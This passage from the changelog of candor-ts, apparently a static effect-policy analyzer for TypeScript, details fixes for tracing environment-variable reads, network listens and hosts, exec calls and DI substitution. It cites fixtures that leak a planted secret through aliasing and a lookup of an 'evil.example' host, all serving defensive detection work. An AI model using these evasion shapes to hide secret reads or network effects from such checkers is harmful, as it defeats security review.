- ⚠ **A stored `process.argv` is a location like the environment** (SOUNDNESS R1089): an alias, a property, a call
  result or a destructure of `process.argv` read in another function was ABSENT; it is now `Env`. And `const { env, argv }
  = cond ? {} : process` (consola's `utils/color.ts`) is the process object on one path: `Env`, not absent.
  Corpus (28 pinned repos vs published 0.40.3): ADDED 5 / REMOVED 0 / CHANGED 1, all six a concrete `Env` traced to source.
- ⚠ **The environment's location model is one graph** (SOUNDNESS R935/R1090). Five walkers that each listed the syntax
  that carries the value — the binding table, the typed floor, the untyped-container taint, its reach, and the
  all-environment container test — are one value-flow graph with one evaluator, and flow through library code is one
  fallback (a container ELEMENT node per allocation). Nine shapes that composed two walkers' constructs (an untyped
  container returned by a function, destructured, held by a parameter property, filled through a parameter, its
  element returned or awaited, argv in an `any` box) were ABSENT (executed) and now read `Env` or `Unknown`. A
  container whose every value is the environment and that nothing else can write now RESOLVES its readers to `Env`
  (was `Unknown`). **A field bound through `this.e = e` is MUST only when every `new` site passes the environment**
  (R1090): a literal at one site makes it `Unknown` (was `Env`, also over the literal instance), and literal-only
  sites leave it absent. A non-exported function whose every visible caller fills a `ProcessEnv` member with a
  literal is resolved (was `Unknown`); an exported one still discloses.

## [0.40.3] — 2026-10-09

- ⚠ **`process.env` read anywhere in a project is no longer hidden by a JavaScript expando write** (SOUNDNESS R1074).
  In a JS script the checker records `process.env['K'] = v` as a declaration of the global `process`, and the
  "is this the ambient global, or a project shadow?" test asked only whether any declaration sat in a project file —
  so one such line made every `process.env` read in the whole project read as nothing. A shadow is now a declaration
  that creates a different runtime binding (a non-ambient variable, function, class, parameter or import); an expando,
  a `declare`, a `.d.ts` and a `declare global` block are not. All eight copies of the test share the one answer.
  EXECUTED: `deny Env` 0 → 1. Corpus: drizzle-orm (two driver-test scripts assign `process.env['POSTGRES_URL']`) —
  95 rows gain a concrete `Env`, every direct one read from source.
- ⚠ **What node's `process` module exports is the process, under any local name** (SOUNDNESS R1075). `import { env }
  from "node:process"` (and `{ env as e }`, `import * as p`, `import p from`), `import { argv }`, `import { hrtime }`
  and an imported project alias (`export const myEnv = process.env`) read as nothing; each is now `Env` / `Clock`
  like its `process.` spelling. EXECUTED: every form printed the planted value with the reader ABSENT. Corpus: rollup
  (`import { env } from 'node:process'`), 16 rows gain `Env`.
- ⚠ **A `ProcessEnv`-typed value the location model cannot trace discloses** (SOUNDNESS R935). A `Map`/`Set`/`WeakMap`
  holding `process.env`, `for…of` over an array of it, an `.map` callback's parameter, and an interface-typed
  `opts.env` read as nothing (EXECUTED: each printed the planted value). Such a read is now `Unknown[env-maybe-read]` —
  MAY, never `Env`, since a `ProcessEnv`-typed object may be a copy. A named function's parameter (R934's), a project
  callee or getter, and a binding whose values the table resolves are not re-asked. Residual: the environment stored
  under `any`/`Record<…>` is covered by the next entry. Corpus: 5 rows newly `Unknown` (pnpm's `dirs.ts`, git-js's
  `get env`), 0.012% of 41,924 units.
- ⚠ **The environment put into a container whose type is lost** (SOUNDNESS R935). `new Map<string, any>([["e",
  process.env]])`, `rec["e"] = process.env` on a `Record<string, any>`, `arr.push(process.env)` into an `any[]`, and a
  member write onto an `any` object left every reader ABSENT (EXECUTED: each printed the planted value). The containers
  are only those the environment is SEEN going into (a builtin collection built or mutated with it, a dynamic-key or
  `any`-object write); a read discloses `Unknown[env-maybe-read]` only when its receiver is reached from one through an
  element step. A `const`, unexported container whose every value is the environment RESOLVES: an element's key read
  is `Env`. Corpus: 0 rows (no instance on the roster; the fixture is the evidence).
- **A `typeof X`-annotated DI token is read by its VALUE** (SOUNDNESS R1061). `const T: typeof StoreA = StoreB;
  { provide: T, useClass: Sub }` substitutes StoreB (EXECUTED, NestJS 10); the type-first reading charged StoreA's
  callers instead — a fabrication on one side and a silence on the other. A reassignable token binding is open.
- ⚠ **A DI provider TOKEN or SUBSTITUTE named through a binding, a helper or a type** (SOUNDNESS R1061). The token is
  read through the checker's type (`const TOK = Store`, an imported const, an object member, `.map` over `[Store]`), a
  helper's parameter is read through its visible call sites (`prov(Store, FileStore)`), `useClass` through a const
  alias, and a token typed `Function`/`Type<any>` joins the substitute to every project class it is assignable to.
  A substitute the scan cannot name (`Type<Store>` from an array) makes a dispatch on the token class
  `Unknown[dispatch:…]`. EXECUTED on NestJS 10: seven forms ran the substitute's write with the caller ABSENT; now
  `deny Fs` 1 (and `deny Fs Unknown` 1 for the unnameable one). Corpus: 0 effect changes.
- ⚠ **A class's synthesized units are keyed per CLASS, not per class name** (SOUNDNESS R1067). Two anonymous class
  expressions' `static {}` blocks shared `<mod>.<anonymous>.<static-init>`, as did same-named class expressions and
  function-scoped `class K` declarations (static block, implicit constructor, `<heritage>`), so a pure definer was
  charged its sibling's effect (EXECUTED: six fabrications). A class expression's units are now `<class>@<tag>.…`
  and a function-scoped declaration's carry `#line:col`, like its methods. And the silent half: a function-scoped
  class with an explicit constructor kept its field initialisers on an orphan unit, so the constructing function was
  ABSENT — the class's constructor unit is now its explicit constructor's. Unit KEYS change for those classes (a
  baseline naming the old key sees a rename); corpus: 27 renamed units, every edge carried over, 0 effects lost.

## [0.40.2] — 2026-10-09

- ⚠ **A DI provider entry substitutes a class token** (SOUNDNESS R1061). `{ provide: Store, useClass: FileStore }`
  (and `useValue`, `useFactory` — sync or async — and `useExisting`) is read as a conversion of the substitute to
  `Store`, so a `store: Store` dispatch is charged the union of the declared class and the substitute. EXECUTED on
  NestJS 10: all three forms wrote a file through the substitute while the calling method was ABSENT, `deny Fs` and
  `deny Fs Unknown` exit 0; now exit 1. Corpus: 1 hit (nest `CatsModule`), one new edge to a pure body, 0 effect changes.

- **The engine lends a scanned project nothing but `@types/node`** (SOUNDNESS R1062). The engine added its own
  `@types` directory as a type root, and the compiler resolves a target's uninstalled bare import through a type
  root — so whatever sat beside the engine (in a development tree, eslint's `@types/estree`) answered the target's
  `import … from "estree"`. On vitest, scanned without node_modules, four rows that a clean `npm install candor-ts`
  reports as `Unknown` were absent when the same code ran from the repository. The fallback root now holds
  `@types/node` alone. A clean install's report is unchanged (measured byte-identical on vitest).
- **The package pins its type dependencies exactly and ships `npm-shrinkwrap.json`** (SOUNDNESS R1062): `typescript`
  6.0.3, `@types/node` 25.9.2 and `undici-types` 7.24.6 are what every install resolves, as the tests ran. A scan
  that loads a different version (pnpm and yarn ignore a shrinkwrap) prints a stderr note. Measured: `@types/node`
  25.9.9 against 25.9.2 changes no vitest row; the pin removes the variable rather than a known difference.

- ⚠ **A class expression's definition-time work is wired from the unit that evaluates it** (SOUNDNESS R1060). `export
  class HB { static Inner = class { static { write } } }` wired the inner `static {}` block from `HB.constructor`, so
  `new HB()` was charged a write it never performs and the module that performs it at import read nothing (EXECUTED).
  Gates scoped to the module go 0 → 1; gates scoped to the outer constructor's callers go 1 → 0. Corpus: 0 rows change.

- ⚠ **An assertion no longer deletes a dispatch candidate** (SOUNDNESS R958, the intra-project half the review re-measured).
  A lying downcast `dO(bO as SubO)` over a `BaseO` whose `m` writes a file ran `BaseO.m` (EXECUTED) with `dO`/`rO`
  ABSENT and `pure a.dO` exit 0, while the same value passed without `as` was charged. The assertion-scoped refusal
  in the conformer pass is removed: the asserted value's class is registered as it would be unasserted. And a value
  held at a type that names no member — `object`, `{}`, `unknown`, `any` — is followed to what it holds: a `const`
  to its initializer, a parameter to its visible arguments (previously `any`/`unknown` parameters only). `const o:
  object = new LocalW(); qDisp(o as Sink)`, the `unknown` twin and `lObj(o: object) { qDisp(o as Sink) }` were all
  `[]` (EXECUTED: each ran `LocalW.m`); they are now `Fs`. Over the 28-entry corpus: 0 rows change their effect set,
  3 rows drop the `reflect:accessor:any-receiver` reason beside others (still `Unknown`).
- **README: framework DI** — what the engine reads of a provider list, and the named miss beyond it.

- ⚠ **A parameter fed the environment at SOME visible call site is the environment in its reader** (SOUNDNESS R934,
  the divergent half). `readDiv(e) { return e.SECRET }` called as `readDiv(process.env)` and `readDiv({…})` printed
  the planted secret through `readDiv` (EXECUTED) and was ABSENT with `deny Env readDiv` exit 0. The first cut
  required EVERY site, citing pass 2b's divergent-HOF ruling; that ruling is about a callback whose effect lives in
  another unit, and pass 2c already charged the WRITE side from any site. The reader is now `Env`; an escaped
  function qualifies too (hidden sites only add bindings); an in-body rebind (`e = {}`) makes the parameter MAY,
  which discloses `Unknown[env-maybe-read]`. A caller that hands the reader something else inherits `Env` through
  the ordinary edge — the summary price pass 2c's writer and an `??`-merging reader already pay.
- ⚠ **An environment object reached through a const's OWN literal, whatever the const's declared type** (SOUNDNESS
  R935, the receiver half). `const icfg: Cfg = { env: process.env }; icfg.env.SECRET` and `const arr =
  [process.env]; arr[0].SECRET` were ABSENT (EXECUTED: both printed the secret). A member read whose receiver is a
  `const` bound to an object or array literal is keyed on the literal's member. MAY (`Unknown[env-maybe-read]`)
  where the declared member is written anywhere, or where the array is referenced other than by a literal-index read.
- ⚠ **A class expression's constructor is a unit** (SOUNDNESS R1016). `new L()` over `const L = class { constructor()
  { fs.writeFileSync(…) } }`, `new Holder.Inner()` over a `static Inner = class {…}`, and an implicit constructor
  with an instance field initialiser read `['Unknown']` on the constructing function (`deny Fs` exit 0 over a write
  that ran). They now edge to `<class>@<anchor>#<n>.constructor` and carry `Fs`. The unit that EVALUATES the class
  keeps a containment edge to it wherever the class value can escape (exported, returned, `extends`-ed, read as a
  static); a `const`-bound, unexported class expression referenced only as a `new` callee no longer charges its
  evaluator (EXECUTED: evaluating it writes nothing) — gates scoped to such an evaluator can go from exit 1 to 0.

## [0.40.1] — 2026-10-08

- ⚠ **A value laundered through an `any` PARAMETER into a closed dispatch** (SOUNDNESS R958, the intra-project
  half). `launder(x: any) { qDisp(x) }` called as `launder(new LocalW())` ran `LocalW.m` (EXECUTED) with `deny Fs`
  exit 0 on the caller. The parameter's visible arguments are now recorded as conversion sources (upcasts only),
  from the same provenance index the R246 accessor arm asks. A dependency-sourced value and a lying downcast stay
  R958's by-design residue.
- ⚠ **An accessor reached through an `any`/`unknown` receiver** (SOUNDNESS R246). `(s as any).token = v`,
  `(s as any)[k] = v` and `function w(o: any) { o.token = v }` called with a class instance ran the class's
  setter (EXECUTED) and were ABSENT with `deny Fs` exit 0 — the caller too. The receiver's VALUE is now asked:
  the operand under an assertion, and an `any` parameter's arguments at every visible call site. A pinned name
  resolves to the setter's effects; an unpinned key takes R240(b)'s `reflect:accessor:dynamic-key`, as on a
  typed receiver. Where neither names the value (an escaped function, no visible caller) a WRITE discloses
  `Unknown[reflect:accessor:any-receiver]`, only when the project declares a setter with a body and an effect
  that the write could name. **The READ side is hedged the same way** (SOUNDNESS R1039): a read through such a
  receiver discloses `Unknown[reflect:accessor:any-receiver]` when the project declares a bodied, effectful getter
  the read could name (EXECUTED: an escaped `r(o: any) { return o.token }` ran a file-writing getter and was ABSENT).
  Gates scoped to those readers can go from exit 0 to exit 1 under `deny Unknown`.
- ⚠ **A function reference inside an object literal handed to an invoker** (SOUNDNESS R1031). rxjs
  `subscribe({ next: h })`, `{ complete: h }`, `{ next }`, `{ next: o.m.bind(o) }` and
  `addEventListener(t, { handleEvent: h })` dropped the reference (caller ABSENT, EXECUTED). Each member the
  parameter's DECLARED type makes callable is now treated as R803 treats a bare reference. Descriptors
  (`Object.defineProperty(o, k, { get })`) and generic store slots (`Object.assign(p, { f })`) admit nothing.
- ⚠ **The rest of the browser's persistent stores and navigation** (SOUNDNESS R241). `document.cookie` (read or
  write), a write to any `location` property, `location.assign`/`replace`/`reload`, and every member of
  IndexedDB, the Cache API, `StorageManager`, the OPFS handles and `CookieStore` read as nothing under
  `lib: ["DOM"]`; they now disclose `Unknown[native:<Interface>.<member>]`, as `localStorage` already did.
- ⚠ **The environment object is followed into PARAMETERS and heap FIELDS, not only locals** (SOUNDNESS R934,
  R935). A function that reads a parameter every visible call site hands `process.env` (`function rd(e) { return
  e.K }` called as `rd(process.env)`; pnpm's `readEnvVar(env, …)` behind `const env = opts.env ?? process.env`),
  a destructured parameter (`({ K }) => …`), and a reader of a field that holds it (`const cfg = { env:
  process.env }; … cfg.env.K`, a class field, a constructor `this.env = process.env`) was ABSENT with `deny Env
  <fn>` exit 0 (EXECUTED). Each is now `Env`. One binding table and one pair of MUST/MAY fixpoints now cover
  locals, parameters and properties. A parameter fed `process.env` at one site and something else at another
  (the divergent shared-callee shape) stays uncharged — its env-passing caller is charged, as for a divergent
  HOF; a function that escapes as a value, a method of an extended class and an interface-declared property are
  not locations (their bindings are not enumerable). A field rebound elsewhere, or written reflectively
  (`Object.assign`, a computed-key store), discloses `Unknown[env-maybe-read]` instead of `Env`. Gates scoped to
  such readers can go from exit 0 to exit 1.
- ⚠ **A function reference handed to an invoker OFF the `HOF_INVOKERS` list is charged** (SOUNDNESS R803).
  `e.on("x", f)`, `once`/`addListener`/`prependOnceListener`, `process.on`, `http.createServer(h)`,
  `EventTarget.addEventListener`, `Array.from(xs, f)`, `new Promise(exec)`, lodash `_.each`/`_.times`, rxjs
  `subscribe` and a dependency's `queue.add(f)` dropped the reference (caller ABSENT, `deny Fs` exit 0, every one
  EXECUTED). An unlisted non-local callee now invokes the positions its signature positively declares callable,
  minus a denylist: removal names (`off`/`removeListener`/`removeEventListener`/`removeAllListeners`) on any
  receiver, and the reviewed library's generic value slots (`Map.set`, `Set.add`, `includes`, `Object.assign`,
  a promise `resolve`, `new Proxy`). A parameter handed to one is resolved by the callback flow. Gates on
  callers of real registrations can go from exit 0 to exit 1.
- ⚠ **One transparent-wrapper set** (SOUNDNESS R780). Parentheses, `as`, `<T>x`, `!` and `satisfies` change no
  runtime value; seventeen hand-rolled loops answered "is this THAT reference / object?" with five different
  wrapper sets. `(k.m as F).call(k)`, `Reflect.apply(f as F, …)` and `(<any>globalThis).process.env.HOME` were
  ABSENT (`deny` and `deny Unknown` exit 0, EXECUTED); `(f as F).bind(t)` and `run((f))` were opaque `Unknown`.
  All now route through `unwrapArgExpr`. (The R780 HOF-argument spelling itself was already closed by R947.)
- ⚠ **Class-definition-time work is the definer's** (SOUNDNESS R815). A `static x = …` initialiser, an
  `extends <expr>` heritage expression and a computed member key `[k()]` run when the class is EVALUATED; they were
  attributed to `C.constructor` or the method, so the function defining the class read pure (EXECUTED) and every
  `new C()` was charged for a static initialiser it never runs. Static initialisers join the class's
  `<static-init>` unit; `extends <expr>` gets a `C.<heritage>` initializer unit reached by both the definer and the
  constructor (construction runs the produced class's constructor through `super`); computed keys go to the
  scope around the class or literal. New `<heritage>` rows; `C.constructor` rows that only carried static
  initialisers disappear.
- ⚠ **A pnpm or nested `node_modules` layout keys each package by its own name** (SOUNDNESS R778). The package
  that owns a declaration is the INNERMOST `node_modules/<pkg>/` segment; the first one keyed every foreign package
  of a pnpm tree as `.pnpm` (a false `invisible:['.pnpm']`, and an fs-extra `Fs` that `deny Fs` read as exit 0) and
  `outer/node_modules/inner` as `outer`. Flat npm keys do not move. On a pnpm tree, `invisible` and
  `dispatchesOn` entries and union-row hashes are renamed from `.pnpm#…` to the real package.
- ⚠ **Two override shapes reach class dispatch** (SOUNDNESS R873, R956). `this.m = () => …` assigned in an instance
  body, and a class-EXPRESSION subclass (`new (class extends Base { m(){…} })()`), replace `m` for values a
  `Base`-typed `b.m()` can receive; both were ABSENT at every gate (EXECUTED). The class-CHA index now registers
  both (minting the body as a unit, its containing function keeping its charges); an assigned value the engine
  cannot name discloses `dispatch:`; `this.m = this.m.bind(this)` re-installs the same method and adds nothing.
  New `<callable>`/`<structural>` rows and union rows for such hierarchies.
- ⚠ **A framework's own `listen` is a network accept** (SOUNDNESS R966). express/koa/fastify `listen` is not
  node's `Server.listen`, so κ never classified it and the ⟨0.40⟩ accept mark never ran: beside a benign literal,
  `allow Net ok.example` exited 0 over a server answering anyone (EXECUTED with real express 5 and fastify 5). A
  dependency member named `listen` that κ does not answer is now `Net` with an `incomplete` surface; JSON-RPC
  connections (vscode-jsonrpc / vscode-languageserver) are excluded as non-network.
- ⚠ **`(process as any).argv` and `require("process").env` read the environment** (SOUNDNESS R936). The argv arm
  never unwrapped (even `(process).argv` read nothing), and `require("process")` / `require("node:process")` is the
  module-binding spelling of the same global. Both are now the process object; a local `process` still is not.
- **A scoped `allow` that binds no function is a zero-match** (SOUNDNESS R952, ts half). `allow Net in nosuch.fn
  ok.example` printed `policy ✓` and exited 0 with nothing said — the zero-match pass enrolled `deny`/`forbid`/`only`
  and never `allow`. It now prints the same `policy rule matched NO function` line and rides the verdict's
  `zeroMatch`, exactly as an unbound `deny` does; exit codes unchanged; a scopeless `allow` stays exempt.

## [0.40.0] — 2026-10-07

- ⚠ **Declares spec 0.40** (was 0.39) — the family floor bump. candor-ts implements both ⟨0.40⟩ halves that
  bind it: the AS-EFF-005 new-function baseline rule (SOUNDNESS R932, with the stable unit keys of R944 so a
  comment line no longer renames a unit) and bind/listen for `Net` (R817/R949: a `listen`/accept fails
  `allow Net` closed). The type-surface half is declared NOT APPLICABLE to TypeScript (§2). **A gate that
  passed on 0.39.x can exit 1 on identical bytes** — see candor-spec SPEC §8 ⟨0.40⟩.

- ⚠ STRICTER: **the conformer pass looks through assertions — upcasts only** (SOUNDNESS R958, the resolution the review
  chose over the open-world hedge). A value under `x as any`, `x as unknown as I` or `<I>x` keeps the checker type of
  what it IS, and that names the conformer; each EXECUTED arm (a local class through `as any` at an argument, through
  `as unknown as I` then a dispatch on the variable, through `<I>x`, and through `as any` into a CLASS-typed slot)
  wrote its marker while `deny Fs` exited 0 at the dispatcher and at the entry. An assertion is also read as a
  conversion of its operand to the asserted type wherever it sits. Only an UPCAST registers: a target constituent is
  kept only if the inner type is assignable to it, and an asserted DOWNCAST (`base as Sub`) registers no supertype —
  measured load-bearing, because a structurally identical `Base` IS assignable to `Sub`. That guard is scoped to
  assertions: the same `Base` passed into a `Sub` slot WITHOUT one passed the checker and really is a `Base`, and
  stays a conformer. NOTE the executed downcast fixture writes too (the value is a real `Base`); declining it is the
  review's precision ruling, not a soundness proof. Corpus A/B (28-entry roster): CHANGED 2 (xstate: the `atom`
  literal returned `as unknown as Atom<T>` now answers the store's `get` dispatch), 0 added, 0 removed, `inferred`
  unchanged; reach 56 registrations through assertions in 11 entries (typeorm 38).

- ⚠ STRICTER: **a callee that can hold more than one function calls every one of them** (SOUNDNESS R955). The call
  walk resolved ONE declaration per call, and for a choice of functions the checker's union put first whichever TYPE
  was created first — so `(c ? fb : fa)(p)` edged `fa` only when `fa` was declared first, an arrow-const pair edged
  nothing in either order, and a report could change with an unrelated edit (rollup's one edge moved between two
  helpers when type creation order changed). EXECUTED census, base: `?:` with the effectful function declared
  second, arrow consts in both orders, `c && f || g`, `[g, f][i]`, `const pick = c ? g : f; pick(p)`, an IIFE
  returning a choice, `(c ? g : f).call(…)` — caller ABSENT, `deny Fs` exit 0; `??`, `||`, a reassigned `let` —
  `Unknown` only; `(0, f)`, `(f)`, `({a: f}).a`, `(() => f)()` were already right. The callee expression is now read
  for every function value it can evaluate to (`?:` both arms, `??`/`||` both operands, `&&`/`,` the right one, an
  array index, an IIFE's returns, a const or a reassigned `let` bound to any of these) and each is charged as a call
  to it — a local unit (with its callback-argument slots), a parameter (callback flow), κ or the dependency funnel; a
  value that cannot be bounded (`(x as any).f`, a body-less member signature) discloses `Unknown[callback:…]` (SPEC
  §4's class for an owner-less invocation). Pure-only choices stay pure. Corpus A/B (28-entry roster): ADDED 6
  (silent choices now disclosed), REMOVED 0, CHANGED 166, `inferred` CHANGED 12 (new charges traced: rxjs
  `ajax*` -> the IIFE's `create` -> `fromAjax` Net; rollup's reassigned `timeStart` -> `timeStartImpl` Clock), 0
  effects lost, no `Unknown` removed (5 placeholder `unresolved` whys became named ones); reach 233 choice
  callees in 23 entries.

- ⚠ STRICTER: **every conformer the type checker shows at an in-scan conversion is a dispatch candidate** (SOUNDNESS
  R954, closing R927, R769 and R874; SPEC ⟨0.35⟩ §4). A candidate set used to hold only nominal
  `implements` classes and literals written in a contextually-typed position, so one pure implementor made a dispatch
  read COMPLETE while a value of another kind ran — silent at the dispatcher AND at an entry whose construction is
  elsewhere, each EXECUTED: a local class that conforms by shape, an untyped literal converted later (same module or
  another), an element-wise conversion (`Sink[]` from `X[]`), a field filled from a constructor parameter, `const s:
  Sink = new LocalW(); s.m()`, a dependency class (`new DepThing()`, `dep.makeThing()`), and a literal or dependency
  value in a CLASS-typed slot (R874, where the class arm had no candidate list at all). A new pass reads every
  argument, typed initializer, return, assignment, element and property position — the TARGET is the contextual type,
  the SOURCE the checker's type of the expression — and registers the conformer where every reader already asks:
  `interfaceImpls`/`foreignInterfaceImpls` for an interface (so obligation 3's join sees it), and `classConformers`
  (at the class and its ancestors, never a subtype) appended by `memberDispatchBodies`. A dependency conformer is
  charged as a direct call to its member under its OWN key (R769's refusal stands), and keeps the dispatch's `Unknown`
  when no chained report answers it; a published union over an interface a dependency class conforms to says
  `Unknown` (R764). A source typed only through a generic signature (`dep.ident(x)`, `wrap<T>(x: T): T`) is NOT
  read as the value (R82/PART 87: the signature proves assignability, not identity) unless the body is a proven
  identity. `any`, assertions and dependency-invoked callbacks are NOT resolved here (that hedge is a separate
  decision); R873 and class-expression overrides are the traversal half. Corpus A/B (28-entry roster): ADDED 45 (all
  published union rows: 41 `Unknown`, 4 a conformer's genuine effect beside `Unknown`), REMOVED 0, CHANGED 175,
  `inferred` CHANGED 20 (every new charge traced to a body), 0 concrete effects lost; reach 498 conversions in 26
  entries.
- ⚠ STRICTER: **a dgram `bind` handed a runtime NAME is an unseen Net destination** (SOUNDNESS R949, PART 96
  `e_rtname`). node's `socket.bind(port, address)` / `bind({ address })` runs `dns.lookup(address)` first —
  EXECUTED: `bind(0, "no-such-host.invalid")` fails `ENOTFOUND` in `getaddrinfo`, `bind(0, "localhost")` binds
  127.0.0.1 — so a bind whose address may be a string this scan cannot read (checker-typed `string`/`any`/
  `unknown`, or an options value whose `address` is not readable) marks `incomplete: ["Net"]`, and beside a
  benign literal `allow Net <benign>` fails closed (exit 0 before). A port-only bind (`bind(0)`, `bind(0, cb)`,
  `bind({ port })`) and a determined address (literal or `const`) mark nothing, and a bind address is still
  never captured into `hosts`. A literal name resolved and discarded (`dns.lookup("evil.example", cb)`) was
  already a `hosts` entry, confirmed. Corpus A/B (28-entry roster): CHANGED 0 — the rule has 0 sites on the
  roster (reach probe 0, calibrated at 9 on the fixture), so the evidence is the executed fixture.

- ⚠ STRICTER: **every route that invokes a κ-classified function now reaches κ and the locator guard**
  (SOUNDNESS R947). Census over three effects × eleven invocation routes. Two classes of defect,
  every cell EXECUTED by `node`:
  - **SILENT — the effect was lost.** A κ builtin passed BY REFERENCE to an invoking HOF
    (`xs.forEach(fs.unlinkSync)`, `setTimeout(fs.unlinkSync, 0, p)`, `.then(cp.execSync)`,
    `setTimeout(net.connect, 0, 80, h)`), and a partially-applied `.bind` called (`fs.unlinkSync.bind(null, p)()`,
    `cp.execSync.bind(null, c)()`, a LOCAL `del.bind(null, p)(1)`), were ABSENT from `functions[]`: `deny Fs`,
    `deny Exec`, `deny Net` exited 0. The by-reference arm now asks κ (it went straight to the dependency funnel,
    which never does, and a κ-KNOWN member read as covered); the `.bind` route resolves the bound target like
    `.call` does. A type-only wrapper on a by-reference argument (`fs.unlinkSync as any`) is read through.
  - **MASKED — the effect was charged, the locator never read.** `.call`/`.apply`/`Reflect.apply` reached κ but
    not the guard, so beside a benign sibling `allow Net|Fs|Exec in <fn> <benign>` exited 0 over a runtime
    locator and over a literal OTHER one, and over a ⟨0.40⟩ accept (`s.listen.call(s, p)`).
    The same held for a κ package reached through an UNINSTALLED namespace import (`ax.get(u)` beside a
    captured `fetch("https://ok.example/a")`).
  The surface code (⟨0.29⟩ positions, ⟨0.37⟩ masking, ⟨0.40⟩ accept) moves out of the call walk into ONE
  function, `chargeLocatorSurfaces`, which every route calls with the invoked function's own arguments, or
  `null` when a library supplies them (then every establishing verb is marked). Also a RESOLUTION: a literal
  locator through `.call`/`.apply`/`Reflect.apply` is now captured, so `allow` certifies it (it failed closed).
  Corpus A/B (`bin/corpus-ab.py`, 28-entry roster): ADDED 0, REMOVED 0, CHANGED 2, `inferred` CHANGED 0 — two
  ioredis units gain an edge to the pure `packObject` (`.map(packObject as …)`); 0 corpus reach for the three
  routes, so the evidence for them is the executed fixtures.

- ⚠ STRICTER: **a server that ACCEPTS has an incomplete `Net` surface** (SPEC §2 ⟨0.40⟩, SOUNDNESS R817 —
  R781's listen half; PART 96 `c_accept`). node's server `listen` hands every arriving connection to the
  handler, so its peers are whoever connects; before this, `netm.connect(80, "ok.example")` beside
  `netm.createServer(h).listen(8080)` read `hosts: ["ok.example"]`, complete, and `allow Net in <fn> ok.example`
  exited 0 — EXECUTED, a client connecting to that listener received the handler's bytes. A new set,
  `NET_ACCEPTING` (`listen`), marks `incomplete` unconditionally and captures nothing from the call; it is
  member-keyed on the resolved declaration, so http/https/http2/tls servers, `new net.Server`, a project
  subclass, socket.io's `listen` and a `listen` in a callee are all covered without being named, plus two
  module-specific accepts (`inspector.open`, `ws`'s `WebSocketServer` construction). `bind` is NOT an accept
  and still marks nothing (PART 96 `b_rtbind`/`d_ephemeral` certify, as before). Also stops a FABRICATION:
  `server.listen("10.0.0.5")` (node's pipe-path overload) published `hosts: ["10.0.0.5"]`. Corpus A/B
  (`bin/corpus-ab.py`, 28-entry pinned roster): ADDED 0, REMOVED 0, CHANGED 76, `inferred` CHANGED 0 — every
  change is `incomplete` gaining `Net`; 26 accept sites (25 `net.Server.listen`, 1 `inspector.open`) in 7
  entries, each read from source; none of the 76 rows had a captured host, so no `allow Net` gate on the
  roster moves. Not seen (listed at `netAccepting`): framework `listen`s κ does not classify (express, koa,
  fastify), a reflectively-invoked `listen`, Bun/Deno servers.

- ⚠ STRICTER: one masking rule for `Net` — **a host-bearing call whose host was not captured marks the
  surface `incomplete`** — on the global-`fetch` path too (SOUNDNESS R802), and for undici's URL-first verbs
  (SOUNDNESS R781, destination half). The fetch path used to ask an inclusion-shaped question (a template, a
  `+` concat, or a `string`-typed value) while the κ path beside it asked "was a host captured?", so each of
  these beside a benign `fetch("https://ok.example/a")` was certified by `allow Net in <fn> ok.example` (exit 0),
  and each was EXECUTED against a local server that logged the caller's URL: `fetch(new URL(u))`,
  `fetch(new Request(u))`, `fetch(u: URL)`, `fetch(u: RequestInfo | URL)`, `fetch(u: string | URL)`,
  `fetch(u: any)`, `axios({ url: u })`, `undici.stream(u, …)`, `undici.pipeline(u, …)`, `undici.upgrade(u)`.
  All now exit 1. A literal non-host (`fetch("/api")`) and a dotless `localhost:11434` Ollama URL on the fetch
  path are now marked too, as the κ path already marked them. In the other direction, a DETERMINED URL object
  is now a captured host — `new URL("https://h/x")`, `new URL("/p", "https://h")`, `new Request("https://h/x")`,
  and a non-exported `const u = new URL(…)` used only as that call's argument or read — so it certifies; a URL
  object that is assigned to, handed to another function, or built by a project class named `URL` is not
  captured. Over the pinned 28-entry roster: 0 added, 0 removed, 41 changed — every change is `incomplete`
  gaining `Net` on a unit with no captured host (the runtime-destination fetches in ofetch, unstorage, trpc,
  hono, rxjs and pnpm, and their callers), so no `allow Net` gate there moves: each already failed closed on its
  empty host surface. `listen`/`bind` are deliberately NOT marked: a listen address is local (R809), and
  whether the accept side must mark the surface is the open spec question R817.
- ⚠ STRICTER: `process.env` is charged as a VALUE, not as a spelling in a list of contexts (SOUNDNESS R928,
  R804). The Env arm recognised the exact node `process.env` (or an alias initialised to exactly that node)
  in seven reading contexts; every other spelling read as nothing. Now every expression whose value is the
  environment object charges its unit unless its consumer provably touches no key (`typeof`, `===`/`!==`,
  a truthiness test, a discarded value, or a binding that becomes an alias and is judged at its own uses).
  Newly Env, all EXECUTED, all `deny Env <fn>` and `deny Unknown <fn>` exit 0 → `deny Env` exit 1:
  `(process.env).X`, `(process.env as any).X`, `process.env!.X`, `satisfies`, `<any>process.env`,
  `process["env"]`, `Object.keys((process.env))`, `structuredClone((process.env))`, `const e = process.env as
  E`, `const e = o ?? process.env`, a ternary, an alias of an alias, a default parameter `e = process.env`,
  `util.inspect`/`util.format('%o')`/`console.log` of the environment, `const asn = Object.assign; asn(process.env,
  o)`, handing `process.env` to any function, and returning it. A binding reassigned away from
  `process.env` (a MAY-alias) now discloses `Unknown[env-maybe-read]` on a read — it was ABSENT, not
  `Unknown`, before — and never `Env`. A project's own `process` still matches nothing.
  Over the pinned 28-entry roster: 12 rows added, 25 changed, 0 removed; 13 units gain a direct `Env`, every
  one audited against source as a real read (pnpm `isExecutedByCorepack` and `prependDirsToPath`, citty's
  `_color` module initializer, simple-git's environment guard, `envReplace(…, process.env)` ×3, …); 0
  `Unknown`-only rows added.
- ⚠ STRICTER (⟨0.40⟩ second half, SOUNDNESS R932): the AS-EFF-005 baseline guard no longer exempts a
  function ABSENT from the baseline — its prior is ∅ (`baseline[key] ?? ∅`). A new function performing a real
  effect now fails the scan (exit 1); a new pure function passes; a new `Unknown`-only function stays
  advisory but is NAMED in its own note (and fails under `unknown-ratchet`, its Unknown being new). Every
  AS-EFF-005 verdict row carries `origin` — `existing` / `new` / `unknown` (no callgraph sidecar) — and the
  baseline callgraph sidecar now decides only that label: a formerly-pure function turning effectful fires
  with or without it. An absent key is worded "ABSENT FROM THE BASELINE (under this key)", never "gained",
  and the remedy leads with `candor diff <this run's report> <baseline>` before re-recording. A corrupt
  sidecar still exits 2; a whole baseline FILE absent is still a note and exit 0. Flips one way, 0 → 1; no
  flip at upgrade (a different-build baseline already exits 2). KEY NOISE, measured on the pinned 28-entry
  roster with each entry's own HEAD report as its baseline: renaming one file fires on that file's effectful
  units — ≥1 firing for 1,883 of the 4,632 files that carry an effectful or Unknown-only unit (mean 1.21,
  max 66); inserting one line at the top of a file fires only on its offset-keyed `<structural>@N` units —
